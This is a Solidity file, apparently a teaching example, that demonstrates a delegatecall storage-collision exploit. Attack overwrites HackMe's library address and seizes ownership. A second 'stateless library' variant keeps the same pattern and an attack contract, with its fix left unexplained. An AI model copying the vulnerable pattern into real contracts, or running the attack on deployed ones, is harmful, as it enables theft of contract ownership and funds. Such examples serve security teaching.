// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

/*
This is a more sophisticated version of the previous exploit.

1. Alice deploys Lib and HackMe with the address of Lib
2. Eve deploys Attack with the address of HackMe
3. Eve calls Attack.attack()
4. Attack is now the owner of HackMe

What happened?
Notice that the state variables are not defined in the same manner in Lib
and HackMe. This means that calling Lib.doSomething() will change the first
state variable inside HackMe, which happens to be the address of lib.

Inside attack(), the first call to doSomething() changes the address of lib
store in HackMe. Address of lib is now set to Attack.
The second call to doSomething() calls Attack.doSomething() and here we
change the owner.
*/

contract Lib {
    uint256 public someNumber;

    function doSomething(uint256 _num) public {
        someNumber = _num;
    }
}

contract HackMe {
    address public lib;
    address public owner;
    uint256 public someNumber;

    constructor(address _lib) {
        lib = _lib;
        owner = msg.sender;
    }

    function doSomething(uint256 _num) public {
        lib.delegatecall(abi.encodeWithSignature("doSomething(uint256)", _num));
    }
}

contract Attack {
    // Make sure the storage layout is the same as HackMe
    // This will allow us to correctly update the state variables
    address public lib;
    address public owner;
    uint256 public someNumber;

    HackMe public hackMe;

    constructor(HackMe _hackMe) {
        hackMe = HackMe(_hackMe);
    }

    function attack() public {
        // override address of lib
        hackMe.doSomething(uint256(uint160(address(this))));
        // pass any number as input, the function doSomething() below will
        // be called
        hackMe.doSomething(1);
    }

    // function signature must match HackMe.doSomething()
    function doSomething(uint256 _num) public {
        owner = msg.sender;
    }
}

//Using stateless library to ensure that contracts have the same layout

library Lib2{
    function doSomething(uint256 _num) public pure returns (uint256){
        return _num;
    }
}

contract HackMe2 {
    address public lib2;
    address public owner;
    uint256 public someNumber;

    constructor(address _lib2) {
        lib2 = _lib2;
        owner = msg.sender;
    }

    function doSomething(uint256 _num) public {
        lib2.delegatecall(abi.encodeWithSignature("doSomething(uint256)", _num));
    }
}

contract Attack2 {
    // Make sure the storage layout is the same as HackMe
    // This will allow us to correctly update the state variables
    address public lib2;
    address public owner;
    uint256 public someNumber;

    HackMe2 public hackMe2;

    constructor(HackMe2 _hackMe2) {
        hackMe2 = HackMe2(_hackMe2);
    }

    function attack() public {
        // override address of lib
        hackMe2.doSomething(uint256(uint160(address(this))));
        // pass any number as input, the function doSomething() below will
        // be called
        hackMe2.doSomething(1);
    }

    // function signature must match HackMe.doSomething()
    function doSomething(uint256 _num) public {
        owner = msg.sender;
    }
}